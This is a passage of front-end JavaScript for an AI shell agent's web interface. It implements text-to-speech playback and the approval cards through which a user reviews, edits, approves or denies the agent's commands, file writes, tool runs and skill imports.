    // linear and no maths library hands out a linearizer; until one exists the
    // honest spoken form is the word "formula". A span that fell back to its
    // source (.math-source) is plain text and is read as before.
    if (node.classList.contains("math")) { parts.push("formula"); return; }
    for (const child of node.childNodes) walk(child);
    if (/^(P|LI|H[1-6]|TR|BLOCKQUOTE)$/.test(node.tagName)) parts.push("\n");
  };
  walk(el);
  return parts.join("").replace(/[^\S\n]+/g, " ").replace(/\s*\n\s*/g, "\n").trim();
}

function chunkParagraphs(text) {
  // One chunk per paragraph. Runs of short blocks (list items, one-line
  // headings) group into a single chunk so skip jumps feel like paragraphs,
  // not individual bullets; real paragraphs always stand alone.
  const chunks = [];
  let run = "";
  const flushRun = () => { if (run) { chunks.push(run); run = ""; } };
  for (const block of text.split("\n")) {
    if (block.length < 60) {
      if (run.length + block.length > 250) flushRun();
      run = run ? `${run}\n${block}` : block;
    } else {
      flushRun();
      chunks.push(block);
    }
  }
  flushRun();
  return chunks;
}

function speechLang(text) {
  // Without an explicit lang the engine uses the device's default voice —
  // a Polish phone reads English text with Polish phonemes. Cheap
  // bilingual vote: Polish reliably shows diacritics/stopwords; tie or
  // neither defaults to English.
  const sample = text.slice(0, 600).toLowerCase();
  let polish = (sample.match(/[ąćęłńśźż]/g) || []).length;
  polish += 2 * ((sample.match(/(^|\s)(się|jest|nie|czy|oraz|przez|tego|można|żeby|które)(?=\s|[.,;:!?)]|$)/g) || []).length);
  const english = (sample.match(/(^|\s)(the|and|is|of|to|that|with|this|for|are)(?=\s|[.,;:!?)]|$)/g) || []).length;
  return polish > english ? "pl-PL" : "en-US";
}

function rateLabel() {
  return `${ttsRate}×`;
}

function stopSpeaking() {
  if (!TTS_OK) return;
  player.seq += 1; // orphan any in-flight onend so it can't chain
  speechSynthesis.cancel();
  if (player.box) player.box.classList.remove("active", "paused");
  player.box = null;
  player.utterance = null;
  player.paused = false;
  releaseWakeLock();
  syncTtsDock();
}

function startPlayback(box, el) {
  stopSpeaking();
  const text = speakableText(el);
  if (!text) return;
  player.box = box;
  player.chunks = chunkParagraphs(text);
  box.classList.add("active");
  box.querySelector(".t-rate").textContent = rateLabel();
  acquireWakeLock();
  speakChunk(0);
  syncTtsDock();
}

function speakChunk(index) {
  player.seq += 1;
  const seq = player.seq;
  speechSynthesis.cancel();
  player.index = index;
  player.paused = false;
  player.box.classList.remove("paused");
  const utterance = new SpeechSynthesisUtterance(player.chunks[index]);
  // Detect language PER paragraph, not once for the whole reply: aish often
  // mixes languages (a Polish answer citing an English-created issue), so each
  // chunk is spoken in its own voice instead of forcing one over the lot (#97).
  utterance.lang = speechLang(player.chunks[index]);
  utterance.rate = ttsRate;
  utterance.onend = () => {
    if (seq !== player.seq) return; // cancelled/skipped — a newer speak owns state
    if (player.index + 1 < player.chunks.length) speakChunk(player.index + 1);
    else stopSpeaking();
  };
  utterance.onerror = () => {
    if (seq === player.seq) stopSpeaking();
  };
  player.utterance = utterance;
  speechSynthesis.resume(); // cancel-while-paused leaves WebKit stuck paused
  speechSynthesis.speak(utterance);
  syncTtsDock(); // a skip clears the paused state — keep the dock icon in sync
}

function togglePause() {
  if (player.paused) {
    speechSynthesis.resume();
    player.paused = false;
    acquireWakeLock();
  } else {
    speechSynthesis.pause();
    player.paused = true;
    releaseWakeLock();
  }
  player.box.classList.toggle("paused", player.paused);
  syncTtsDock();
}

function skipChunk(delta) {
  if (!player.box) return;
  const next = Math.min(player.chunks.length - 1, Math.max(0, player.index + delta));
  speakChunk(next);
}

function cycleRate() {
  ttsRate = TTS_RATES[(TTS_RATES.indexOf(ttsRate) + 1) % TTS_RATES.length];
  localStorage.setItem(TTS_RATE_KEY, String(ttsRate));
  if (player.box) {
    player.box.querySelector(".t-rate").textContent = rateLabel();
    speakChunk(player.index); // rate is fixed per utterance — restart the chunk
  }
  syncTtsDock();
}

// A persistent transport for the ACTIVE read-aloud, docked in the composer
// button row so playback stays reachable while you scroll away or type (#106).
// It drives the same global `player` as the per-answer pill — the inline
// speaker still STARTS playback; this bar just mirrors + controls whatever is
// already playing, so there's one source of truth, not a second player.
function buildTtsDock() {
  const dock = $("tts-dock");
  if (!dock || !TTS_OK) return;
  const mkBtn = (cls, label, ...icons) => {
    const b = document.createElement("button");
    b.type = "button"; // inside the composer <form> — must not submit
    b.className = cls;
    b.title = label;
    b.setAttribute("aria-label", label);
    b.append(...icons);
    return b;
  };
  const prev = mkBtn("td-prev", "previous paragraph", skipSvg(false));
  const main = mkBtn("td-main", "pause / resume", pauseIcon(), playIcon());
  const next = mkBtn("td-next", "next paragraph", skipSvg(true));
  const rate = mkBtn("td-rate", "reading speed");
  rate.textContent = rateLabel();
  const stop = mkBtn("td-stop", "stop reading", xIcon());
  prev.onclick = () => skipChunk(-1);
  main.onclick = () => togglePause();
  next.onclick = () => skipChunk(1);
  rate.onclick = cycleRate;
  stop.onclick = stopSpeaking;
  dock.append(prev, main, next, rate, stop);
}

// Reflect the global player onto the composer dock: visible only while a
// read-aloud is active, with the input pushed to its own row (#97 tall
// mechanics) so the transport shares the button row with + / mic / send.
function syncTtsDock() {
  const dock = $("tts-dock");
  if (!dock) return;
  const active = !!player.box;
  dock.hidden = !active;
  $("composer").classList.toggle("tts-on", active);
  dock.classList.toggle("paused", player.paused);
  const rate = dock.querySelector(".td-rate");
  if (rate) rate.textContent = rateLabel();
}

if (TTS_OK) buildTtsDock();

// ---- approval cards ------------------------------------------------------
function onApprovalRequest(event) {
  closeAnswer();
  // A card means the user is deciding — mark the pending run_command step so
  // the trace can say "Approved" (manual) vs "Auto-approved" later (#2).
  if (event.kind === "command" && currentTrace && currentTrace.pending
      && currentTrace.pending.name === "run_command") {
    currentTrace.pending.manual = true;
  }
  // An expanded live timeline eats the vertical space the approval card needs,
  // forcing a scroll (#65). Auto-collapse it and remember to restore once all
  // pending cards are resolved — unless the user already collapsed it.
  if (currentTrace && currentTrace.el.classList.contains("live")
      && currentTrace.el.classList.contains("open")) {
    currentTrace.el.classList.remove("open");
    currentTrace.autoCollapsed = true;
  }
  const card = document.createElement("div");
  card.className = "card";
  card.dataset.id = event.id;
  if (event.kind === "command") {
    card.dataset.summary = event.command;
    buildCommandCard(card, event);
  } else if (event.kind === "write") {
    card.dataset.summary = `${event.verb} ${event.target}`;
    buildWriteCard(card, event);
  } else if (event.kind === "tool") {
    card.dataset.summary = `run ${event.tool}`;
    buildToolCard(card, event);
  } else if (event.kind === "import") {
    card.dataset.summary = `import ${event.skill}`;
    buildImportCard(card, event);
  } else {
    card.dataset.summary = `read ${event.path}`;
    buildReadCard(card, event);
  }
  // Surface the single-key shortcuts (handled by the global keydown). Every
  // shortcut button gets a tooltip; the prominent verdict buttons also get a
  // VISIBLE key badge, but only with a physical keyboard (FINE_POINTER) — a
  // badge is noise on a touch device that can't use it. A builder-set title is
  // kept and the key appended; otherwise the button's own label seeds it (so
  // Install/Trust dir read correctly, not "Approve").
  for (const sc of CARD_SHORTCUTS) {
    const K = sc.key.toUpperCase();
    for (const b of card.querySelectorAll(sc.selector)) {
      b.title = b.title ? `${b.title} (${K})` : `${b.textContent || "Action"} (${K})`;
      if (sc.badge && FINE_POINTER) {
        const kb = document.createElement("span");
        kb.className = "key-badge";
        kb.textContent = K;
        kb.setAttribute("aria-hidden", "true");
        b.appendChild(kb);
      }
    }
  }
  cards.set(event.id, card);
  pendingCards += 1;
  syncPendingApproval(); // the card head says Waiting for approval…, Stop stays on it
  markShown(card); // the clock starts when it goes on screen ([CARD-LATENCY])
  messagesEl.appendChild(card);
  scrollToEnd(true);
  // Modal-like focus (desktop only): the composer usually holds focus, so a
  // bare "A" would type into it instead of approving. Move focus to the card
  // container (NOT the feedback field — that would re-arm editingNow and defeat
  // the shortcut) so the single-key verdicts work immediately. Touch devices
  // have no physical keyboard and popping focus there just fights the composer.
  if (FINE_POINTER) {
    card.tabIndex = -1;
    card.focus({ preventScroll: true });
  }
  notify("aish — approval needed", card.dataset.summary);
}

function title(card, html) {
  const el = document.createElement("div");
  el.className = "card-title";
  el.append(...html);
  card.appendChild(el);
  return el;
}

function buttonRow(card, specs) {
  const row = document.createElement("div");
  row.className = "buttons";
  for (const [label, cls, fn, tooltip] of specs) {
    const b = document.createElement("button");
    b.type = "button";
    b.className = cls;
    b.textContent = label;
    if (tooltip) b.title = tooltip;
    b.onclick = fn;
    row.appendChild(b);
  }
  card.appendChild(row);
  return row;
}

// [CARD-LATENCY-START]
// How long the card had been on screen when it was answered (#306).
//
// The whole consent design rests on the claim that SOME cards are still worth
// spending — the rare, checkable-at-a-glance ones. Nothing measured it. A card
// tapped blind is worse than no card, because it converts a missing control
// into a recorded consent, and a sub-second tap is a blind tap.
//
// performance.now(), because it is monotonic: a clock change, a time-zone
// shift or a phone waking from sleep must not be able to invent a plausible
// number. It measures RENDER → tap, which can only be LONGER than the card was
// really visible (a background tab, a card scrolled off) — so a small value is
// unambiguous evidence and a large one claims nothing, which is the direction
// a measurement is allowed to be wrong in.
//
// Absent, never zero, when this client never rendered the card: a page that
// reloaded and answered a replayed one, a card the server force-denied. The
// server writes an unknown down as unknown rather than supplying a number
// nothing can check.
function markShown(card) {
  card.dataset.shownAt = String(performance.now());
}

function shownExtra(card) {
  const stamped = (card && card.dataset && card.dataset.shownAt) || "";
  const at = stamped ? Number(stamped) : NaN;
  if (!Number.isFinite(at)) return {};
  return { shown_ms: Math.max(0, Math.round(performance.now() - at)) };
}
// [CARD-LATENCY-END]

function answerCard(id, action, extra) {
  const card = cards.get(id);
  const controls = card ? [...card.querySelectorAll("button, input, textarea")] : [];
  // Greying the card is a claim that the GATE has your answer, and the gate is
  // a worker thread parked on a slot that only this message fills. Unreceipted,
  // that claim strands the agent holding a command with a card that looks
  // answered and no way back to it — so the disabling is undone with it
  // ([ACK-LEDGER]). Nothing here re-sends: `bridge.answer` drops a duplicate,
  // but a second verdict the user did not give is not this layer's to invent.
  act({ type: "approval", id, action, ...extra, ...shownExtra(card) }, {
    label: "your answer to the approval",
    lost: () => { for (const c of controls) c.disabled = false; },
  });
  for (const c of controls) c.disabled = true;
  // Hand keyboard focus on: to the next still-pending card if one is stacked,
  // otherwise back to the composer (desktop only — mirrors the modal focus on
  // appear). activeApprovalCard() already skips this now-disabled card.
  if (FINE_POINTER) {
    const next = activeApprovalCard();
    if (next) { next.tabIndex = -1; next.focus({ preventScroll: true }); }
    else if (typeof input !== "undefined" && input) input.focus();
  }
}

// #13/#34: optional feedback typed straight into the approval card. The text
// rides along with WHICHEVER button is pressed — on Deny it explains the
// refusal, on any approval it reaches the model as guidance for this and
// future actions. Typing feedback implies no verdict: Enter just dismisses
// the keyboard, the user still picks a button.
function feedbackField() {
  // One line by default, auto-growing as you type up to a few lines then
  // scrolling (#144): a permanent 2-row box ate vertical space (esp. on mobile)
  // before a comment was even wanted. Enter still inserts a newline; the verdict
  // comes from a button press (feedbackExtra reads .value), nothing here submits.
  const ta = document.createElement("textarea");
  ta.className = "feedback";
  ta.rows = 1;
  ta.placeholder = "Optional comment";
  ta.autocomplete = "off";
  // Mirror resizeInput's grow: reset then set to scrollHeight, capped (~5 lines).
  const grow = () => {
    ta.style.height = "auto";
    ta.style.height = `${Math.min(ta.scrollHeight, 140)}px`;
  };
  ta.addEventListener("input", grow);
  return ta;
}

function feedbackExtra(input) {
  const comment = input.value.trim();
  return comment ? { comment } : {};
}

const CARD_TRIANGLE = '<svg viewBox="0 0 24 24"><path d="M12 3.5 21 19H3z" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"/><path d="M12 10v3.5M12 16.4v.1" stroke="currentColor" stroke-width="1.9" stroke-linecap="round"/></svg>';
const CARD_SHIELD = '<svg viewBox="0 0 24 24"><path d="M12 3.5l7 2.5v5c0 4.2-2.9 7.5-7 9-4.1-1.5-7-4.8-7-9V6z" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linejoin="round"/></svg>';

const FOLDER_SVG = '<svg viewBox="0 0 24 24"><path d="M3.5 6.8a2 2 0 0 1 2-2h3.4l2 2.2h7.6a2 2 0 0 1 2 2v8.2a2 2 0 0 1-2 2h-13a2 2 0 0 1-2-2z" fill="none" stroke="currentColor" stroke-width="1.8"/></svg>';

// Each scope segment maps to the SAME wire action the old per-scope buttons
// sent (server contract in make_web_approvers): the segment picks what an
// Approve remembers, it does not change the message shape.
// The WIRE actions keep saying `session` — that is the protocol, and the
// server's contract in make_web_approvers. Only the words the owner reads
// change: what this scope actually lasts for is this conversation's approver,
// which is a CHAT, and calling it a session made it read as "until the server
// restarts".
const SCOPE_LABELS = {
  approve: "Just once",          // plain approve — this command, this time
  approve_session: "This chat",  // allowlist the shown prefix(es) for this chat
  approve_always: "Always",      // persist the prefix(es) to the allowlist file
  approve_trust: "Trust dir",    // trust the escaping directory for this chat
};

// The explanatory sentence under the segmented control. Dynamic parts
// (prefixes, dirs) go in via textContent — never innerHTML — since they are
// derived from the model-proposed command.
function scopeExplain(action, prefixText, escapeText) {
  const frag = document.createDocumentFragment();
  const mono = (t) => { const s = document.createElement("span"); s.className = "mono"; s.textContent = t; return s; };
  const strong = (t) => { const b = document.createElement("b"); b.textContent = t; return b; };
  if (action === "approve_session") {
    // This scope belongs to this conversation's approver (server_prefixes),
    // not the process — so it lasts for this chat, not "until restart", which
    // is exactly what the old "Session" label was being read as.
    frag.append("Also auto-approve ", mono(prefixText), " for the rest of this chat.");
  } else if (action === "approve_always") {
    frag.append("Save ", mono(prefixText), " to the allowlist — it persists across chats.");
  } else if (action === "approve_trust") {
    frag.append("Trust ", mono(escapeText), " for this chat — anything inside then runs without asking.");
  } else {
    // Default (Just once) mirrors the design: the safe choice, then a hint at
    // what the broader segments would do.
    frag.append("Approve ", strong("only this command, this time."));
    if (prefixText && escapeText) {
      frag.append(" Broader scopes allowlist ", mono(prefixText), " or trust ", mono(escapeText), ".");
    } else if (prefixText) {
      frag.append(" Broader scopes allowlist ", mono(prefixText), ".");
    } else if (escapeText) {
      frag.append(" A broader scope trusts ", mono(escapeText), ".");
    }
  }
  return frag;
}

// The model's stated reason, on the card that gates the action (#252).
//
// A card said WHAT and never WHY, so the owner reverse-engineered the purpose
// from a tool name and its arguments. One wrong guess held a legitimate
// verification step, and the answer that followed was invented in its place.
// The words that would have prevented it already existed — the model wrote
// them beside the tool call — but the chat delivers one narration per task
// (#212) and everything after it, including this, was dropped.
//
// Rendered as a CLAIM, in its own box, and never folded into the preview or
// the args: those are computed by code, this is the model's word for it, and
// one box for both would lend the second the authority of the first.
//
// Absence is rendered too. "It gave no reason" is information — it tells the
// owner he is back to guessing — and it is what makes the silence visible if
// narration ever stops (it exists because of a rule, not a prompt, and a
// measured 0/0/0 turns narrated with that rule off).
//
// Never truncated: the 120-character snippet the trace already keeps cuts the
// incident's sentence at an abbreviation and loses the entire reason.
//
// A long reason FOLDS rather than being cut. The whole text is always in the
// DOM and the clamp is CSS, so nothing is ever destroyed — "never truncated"
// has to survive the fix for "sometimes it is a wall of text". The threshold
// sits well above the incident's own 299 characters, which must never need a
// tap: the case the feature exists for is the case it must not hide.
const INTENT_FOLD_CHARS = 600;

function intentBlock(event) {
  const wrap = document.createElement("div");
  wrap.className = "card-intent";
  const label = document.createElement("div");
  label.className = "card-intent-label";
  label.textContent = "aish says";
  const body = document.createElement("div");
  body.className = "card-intent-text";
  const said = String(event.intent || "").trim();
  if (!said) {
    wrap.classList.add("empty");
    body.textContent = "It gave no reason for this step.";
    wrap.append(label, body);
    return wrap;
  }
  body.textContent = said;
  wrap.append(label, body);
  if (said.length > INTENT_FOLD_CHARS) {
    wrap.classList.add("folded");
    const more = document.createElement("button");
    more.type = "button";
    more.className = "card-intent-more";
    more.textContent = "Show more";
    more.onclick = () => {
      wrap.classList.toggle("open");
      more.textContent = wrap.classList.contains("open") ? "Show less" : "Show more";
    };
    wrap.appendChild(more);
  }
  return wrap;
}

function buildCommandCard(card, event) {
  // #107: reserve the orange (danger) accent for DESTRUCTIVE commands so the
  // warning color keeps its punch; a standard command uses the calmer blue
  // (info) accent — the same as write/diff cards — with a shield icon. This
  // fights the "everything's orange → approve reflex" warning fatigue. It's
  // still an approval gate; the card is just not screaming when it needn't.
  const destructive = Boolean(event.destructive);
  card.classList.add("approval-card", destructive ? "danger" : "info");
  const head = document.createElement("div");
  head.className = destructive ? "card-head danger" : "card-head";
  head.innerHTML =
    `<span class="card-ico">${destructive ? CARD_TRIANGLE : CARD_SHIELD}</span>` +
    `<span class="card-htext"><span class="card-htitle">Approval needed</span>` +
    `<span class="card-hsub"></span></span>`;
  head.querySelector(".card-hsub").textContent =
    destructive ? "Destructive — review before running" : "Runs a shell command";
  card.appendChild(head);

  // $ command box: editable in place via the pencil, plus copy.
  const box = document.createElement("div");
  box.className = "cmd-box";
  const dollar = document.createElement("span");
  dollar.className = "cmd-dollar";
  dollar.textContent = "$";
  const code = document.createElement("span");
  code.className = "cmd-text mono";
  code.textContent = event.command;
  highlightCommand(code); // bash syntax colors (#90); reverted while editing below
  const editBtn = document.createElement("button");
  editBtn.type = "button";
  editBtn.className = "cmd-icon";
  editBtn.title = "Edit the command before running";
  editBtn.appendChild(pencilIcon());
  editBtn.onclick = () => toggleEdit();
  // Group the edit + copy icons so they can stick to the top of the box: on a
  // long multi-line command they stay top-right in view instead of scrolling
  // away or sitting mid-height (#88).
  const cmdTools = document.createElement("div");
  cmdTools.className = "cmd-tools";
  cmdTools.append(editBtn, copyChip(() => code.textContent, "copy command"));
  box.append(dollar, code, cmdTools);
  card.appendChild(box);

  function toggleEdit() {
    if (code.isContentEditable) {
      code.contentEditable = "false";
      code.classList.remove("editing");
      editBtn.classList.remove("active");
      highlightCommand(code); // re-highlight the (possibly edited) command
      return;
    }
    // Editing wants plain text: collapse the highlight spans back to one text
    // node so the caret and contentEditable behave normally.
    code.textContent = code.textContent;
    code.classList.remove("hljs");
    code.contentEditable = "plaintext-only";
    code.classList.add("editing");
    editBtn.classList.add("active");
    code.focus();
    const range = document.createRange();
    range.selectNodeContents(code);
    range.collapse(false);
    const sel = getSelection();
    sel.removeAllRanges();
    sel.addRange(range);
  }

  // where it runs
  const where = document.createElement("div");
  where.className = "card-where";
  where.innerHTML = FOLDER_SVG;
  where.append("runs in ");
  const wpath = document.createElement("span");
  wpath.className = "where-path";
  wpath.textContent = abbreviatePath(currentCwd || "");
  where.appendChild(wpath);
  card.appendChild(where);

  const escapes = event.escapes || [];
  if (escapes.length) card.appendChild(escapeNote(escapes));
  if (event.sandbox_note) card.appendChild(sandboxNote(event.sandbox_note));
  card.appendChild(intentBlock(event));

  const feedback = feedbackField();
  card.appendChild(feedback);

  // Scope segments, driven by what the backend actually offered: "Just once"
  // is always available; Session/Always need allowlist prefixes; Trust dir
  // needs an escaping directory. With nothing but "Just once", the control is
  // pointless — omit it and let Approve mean a plain approve.
  const prefixText = (event.prefixes || []).join(", ");
  const escapeText = escapes.join(", ");
  const actions = ["approve"];
  if (prefixText) actions.push("approve_session", "approve_always");
  if (escapes.length) actions.push("approve_trust");
  let scopeAction = "approve";
  if (actions.length > 1) {
    const scope = document.createElement("div");
    scope.className = "scope";
    const label = document.createElement("div");
    label.className = "scope-label";
    label.textContent = "If approved, remember for";
    const seg = document.createElement("div");
    seg.className = "segmented";
    const explain = document.createElement("div");
    explain.className = "scope-explain";
    const select = (action, btn) => {
      scopeAction = action;
      for (const b of seg.children) b.classList.toggle("active", b === btn);
      explain.replaceChildren(scopeExplain(action, prefixText, escapeText));
    };
    let firstBtn = null;
    for (const action of actions) {
      const b = document.createElement("button");
      b.type = "button";
      b.className = "seg";
      b.textContent = SCOPE_LABELS[action];
      b.onclick = () => select(action, b);
      seg.appendChild(b);
      firstBtn = firstBtn || b;
    }
    scope.append(label, seg, explain);
    card.appendChild(scope);
    select("approve", firstBtn);
  }

  const actionsRow = document.createElement("div");
  actionsRow.className = "card-actions";
  const approveBtn = document.createElement("button");
  approveBtn.type = "button";
  approveBtn.className = "approve";
  approveBtn.textContent = "Approve";
  approveBtn.onclick = () => {
    const edited = code.textContent.trim();
    if (edited && edited !== event.command.trim()) {
      // An edited command flows through the "edit" action exactly as before;
      // the server re-checks the denylist on it. Editing takes precedence over
      // the scope segment (the wire has no edit+scope combination).
      answerCard(event.id, "edit", { command: edited, ...feedbackExtra(feedback) });
    } else {
      answerCard(event.id, scopeAction, feedbackExtra(feedback));
    }
  };
  const denyBtn = document.createElement("button");
  denyBtn.type = "button";
  denyBtn.className = "deny";
  denyBtn.textContent = "Deny";
  denyBtn.onclick = () => answerCard(event.id, "deny", feedbackExtra(feedback));
  actionsRow.append(approveBtn, denyBtn);
  card.appendChild(actionsRow);
}

function buildWriteCard(card, event) {
  card.classList.add("approval-card", "info");
  const head = document.createElement("div");
  head.className = "card-head sep";
  const ico = document.createElement("span");
  ico.className = "card-ico";
  ico.appendChild(pencilIcon());
  const htext = document.createElement("span");
  htext.className = "card-htext";
  const htitle = document.createElement("span");
  htitle.className = "card-htitle";
  // A rule is not a file, to the person approving it. Calling it one made the
  // owner think aish had bypassed its own rule tools and hand-written YAML —
  // he was deciding about a behaviour and the card showed him a text edit.
  const isRule = !!event.rule;
  htitle.textContent = isRule
    ? ({ Created: "New rule", Updated: "Rule change", Retired: "Retire rule" }[
        event.rule_verb
      ] || "Rule")
    : ({ create: "Create file", delete: "Delete file" }[event.verb] || "Edit file");
  const hsub = document.createElement("span");
  hsub.className = isRule ? "card-hsub" : "card-hsub mono";
  hsub.textContent = isRule ? event.rule : relTarget(event.target);
  hsub.title = event.target; // full path on hover
  htext.append(htitle, hsub);
  head.append(ico, htext);
  if (!isRule) {
    // Line counts describe a text edit. For a rule they measure the wrong
    // thing entirely — nobody decides about a rule by how many lines it is.
    const added = document.createElement("span");
    added.className = "card-count add";
    added.textContent = `+${event.added}`;
    const removed = document.createElement("span");
    removed.className = "card-count del";
    removed.textContent = `−${event.removed}`;
    head.append(added, removed);
  }
  card.appendChild(head);

  // The compiled meaning, when the harness sent one (a rule write). It goes
  // ABOVE the diff because the diff is YAML the owner did not write, and what
  // he is agreeing to is the behaviour it describes.
  if (event.note) {
    const note = document.createElement("div");
    note.className = "card-note";
    note.textContent = event.note;
    card.appendChild(note);
  }

  const diff = renderDiff(event.diff || "");
  if (isRule) {
    // Folded away, not removed. The file is still the truth and anyone who
    // wants it is one tap from it — but it is the second thing, not the first.
    const fold = document.createElement("details");
    fold.className = "card-fold";
    const label = document.createElement("summary");
    label.textContent = "Show the file";
    fold.append(label, diff);
    card.appendChild(fold);
  } else {
    card.appendChild(diff);
  }
  card.appendChild(intentBlock(event));

  const feedback = feedbackField();
  card.appendChild(feedback);

  const actionsRow = document.createElement("div");
  actionsRow.className = "card-actions even";
  const approveBtn = document.createElement("button");
  approveBtn.type = "button";
  approveBtn.className = "approve";
  approveBtn.textContent = "Approve";
  approveBtn.onclick = () => answerCard(event.id, "approve", feedbackExtra(feedback));
  const denyBtn = document.createElement("button");
  denyBtn.type = "button";
  denyBtn.className = "deny";
  denyBtn.textContent = "Deny";
  denyBtn.onclick = () => answerCard(event.id, "deny", feedbackExtra(feedback));
  actionsRow.append(approveBtn, denyBtn);
  card.appendChild(actionsRow);
}

// A mutating plugin tool (#141) reuses the write card's shape: header names
// the tool, the body shows the structured args, feedback rides along (deny =
// stop, approve+comment = adjust), and Approve/Deny answer the same way.
function buildToolCard(card, event) {
  card.classList.add("approval-card", "info");
  const head = document.createElement("div");
  head.className = "card-head sep";
  const ico = document.createElement("span");
  ico.className = "card-ico";
  ico.appendChild(wrenchIcon());
  const htext = document.createElement("span");
  htext.className = "card-htext";
  const htitle = document.createElement("span");
  htitle.className = "card-htitle";
  htitle.textContent = "Run tool";
  const hsub = document.createElement("span");
  hsub.className = "card-hsub mono";
  hsub.textContent = event.tool;
  htext.append(htitle, hsub);
  head.append(ico, htext);
  card.appendChild(head);

  // Ground-truth preview (#157): a human-legible description of an otherwise
  // opaque (e.g. id-addressed) action, resolved by the tool itself. Shown
  // prominently; the raw args become a secondary detail below.
  if (event.preview) {
    const prev = document.createElement("div");
    prev.className = "tool-preview";
    prev.textContent = event.preview;
    card.appendChild(prev);
  }

  const argsWrap = document.createElement("div");
  argsWrap.className = "tool-args";
  if (event.preview) argsWrap.classList.add("secondary");
  const entries = Object.entries(event.args || {});
  if (!entries.length) {
    const empty = document.createElement("div");
    empty.className = "tool-arg-empty";
    empty.textContent = "(no arguments)";
    argsWrap.appendChild(empty);
  } else {
    for (const [k, v] of entries) argsWrap.appendChild(toolArgRow(k, v));
  }
  card.appendChild(argsWrap);
  card.appendChild(intentBlock(event));

  // "Always for this skill" (#467 slice 2c). Shown ONLY when the server sent
  // an offer — the agent composed it from the skill's reviewed hashes, so the
  // card can choose it and never invent one. The sentence says what the
  // grant covers and how it ends; the skill name goes in via textContent.
  const always = event.always && event.always.skill ? event.always : null;
  if (always) card.appendChild(skillAlwaysNote(always));

  const feedback = feedbackField();
  card.appendChild(feedback);

  const actionsRow = document.createElement("div");
  actionsRow.className = "card-actions even";
  const approveBtn = document.createElement("button");
  approveBtn.type = "button";
  approveBtn.className = "approve";
  approveBtn.textContent = "Approve";
  approveBtn.onclick = () => answerCard(event.id, "approve", feedbackExtra(feedback));
  const denyBtn = document.createElement("button");
  denyBtn.type = "button";
  denyBtn.className = "deny";
  denyBtn.textContent = "Deny";
  denyBtn.onclick = () => answerCard(event.id, "deny", feedbackExtra(feedback));
  actionsRow.append(approveBtn);
  if (always) {
    // Its own class, NOT `approve`: the A shortcut must keep meaning "this
    // run, this time", never a standing grant.
    const alwaysBtn = document.createElement("button");
    alwaysBtn.type = "button";
    alwaysBtn.className = "always-skill";
    alwaysBtn.textContent = "Always for this skill";
    alwaysBtn.onclick = () =>
      answerCard(event.id, "approve_always_skill", feedbackExtra(feedback));
    actionsRow.append(alwaysBtn);
  }
  actionsRow.append(denyBtn);
  card.appendChild(actionsRow);
}

function skillAlwaysNote(always) {
  const note = document.createElement("div");
  note.className = "scope-explain skill-always";
  const name = document.createElement("span");
  name.className = "mono";
  name.textContent = String(always.skill);
  const count = Number(always.files) || 0;
  note.append(
    "Always for this skill: approve this run, and run ", name,
    ` with no card from now on while its ${count} reviewed file(s) are unchanged.` +
    " A reinstall with different files asks again. `aish skill revoke` withdraws it." +
    " With a comment, the run is held and nothing is remembered."
  );
  return note;
}

// One tool argument as a labeled field. A string is shown RAW (real line breaks,
// no JSON escaping) so an email/issue body reads like text, not one \n-littered
// line; a multi-line value drops to a block layout (label above, value below).
// Non-strings render as pretty JSON.
function toolArgRow(key, value) {
  const row = document.createElement("div");
  row.className = "tool-arg";
  const keyEl = document.createElement("span");
  keyEl.className = "tool-arg-key";
  keyEl.textContent = key;
  const valEl = document.createElement("span");
  valEl.className = "tool-arg-val mono";
  valEl.textContent = prettyArgValue(value);
  if (typeof value === "string" && value.includes("\n")) row.classList.add("block");
  row.append(keyEl, valEl);
  return row;
}

function prettyArgValue(v) {
  if (typeof v === "string") return v;
  if (v === null) return "null";
  if (typeof v === "object") return JSON.stringify(v, null, 2);
  return String(v);
}

// Consolidated review of a whole imported skill (#139): every file's full
// contents (syntax-highlighted, not a diff), risk flags up top, one decision —
// so untrusted code is actually reviewable, not rubber-stamped file-by-file.
function buildImportCard(card, event) {
  card.classList.add("approval-card", "info");
  const head = document.createElement("div");
  head.className = "card-head sep";
  const ico = document.createElement("span");
  ico.className = "card-ico";
  ico.appendChild(wrenchIcon());
  const htext = document.createElement("span");
  htext.className = "card-htext";
  const htitle = document.createElement("span");
  htitle.className = "card-htitle";
  htitle.textContent = event.update ? "Update skill" : "Import skill";
  const hsub = document.createElement("span");
  hsub.className = "card-hsub mono";
  hsub.textContent = event.skill;
  htext.append(htitle, hsub);
  head.append(ico, htext);
  card.appendChild(head);

  if (event.description) {
    const desc = document.createElement("div");
    desc.className = "import-desc";
    desc.textContent = event.description;
    card.appendChild(desc);
  }

  const files = event.files || [];
  const meta = document.createElement("div");
  meta.className = "import-meta";
  meta.textContent = `${files.length} file${files.length === 1 ? "" : "s"} → ${event.dest || ""}`;
  card.appendChild(meta);
  if (event.update) card.appendChild(importUpdateBlock(event.update));

  if ((event.flags || []).length) {
    const warn = document.createElement("div");
    warn.className = "import-flags";
    const t = document.createElement("div");
    t.className = "import-flags-title";
    t.textContent = "⚠ Review closely";
    warn.appendChild(t);
    for (const flag of event.flags) {
      const row = document.createElement("div");
      row.className = "import-flag";
      row.textContent = flag;
      warn.appendChild(row);
    }
    card.appendChild(warn);
  }
  if (event.audit) card.appendChild(importAuditBlock(event.audit));
  if ((event.skipped || []).length) {
    const sk = document.createElement("div");
    sk.className = "import-skipped";
    sk.textContent = `Binary assets skipped (not installed): ${event.skipped.join(", ")}`;
    card.appendChild(sk);
  }
  // Above the file listing, not below it: the whole point of the consolidated
  // review (#139) is that the files are LONG, so a reason placed after them is
  // a reason nobody scrolls back up from.
  card.appendChild(intentBlock(event));

  for (const f of files) {
    const fileHead = document.createElement("div");
    fileHead.className = "import-file-head mono";
    fileHead.textContent = f.path + (f.executable ? "  •exec" : "");
    card.appendChild(fileHead);
    const pre = document.createElement("pre");
    pre.className = "import-file";
    const code = document.createElement("code");
    if (f.lang) code.dataset.lang = f.lang;
    code.textContent = f.content;
    pre.appendChild(code);
    card.appendChild(pre);
  }
  highlightFences(card); // reuse the vendored hljs — real syntax highlighting

  const feedback = feedbackField();
  card.appendChild(feedback);

  const actionsRow = document.createElement("div");
  actionsRow.className = "card-actions even";
  const approveBtn = document.createElement("button");
  approveBtn.type = "button";
  approveBtn.className = "approve";
  approveBtn.textContent = event.update ? "Update" : "Install";
  approveBtn.onclick = () => answerCard(event.id, "approve", feedbackExtra(feedback));
  const denyBtn = document.createElement("button");
  denyBtn.type = "button";
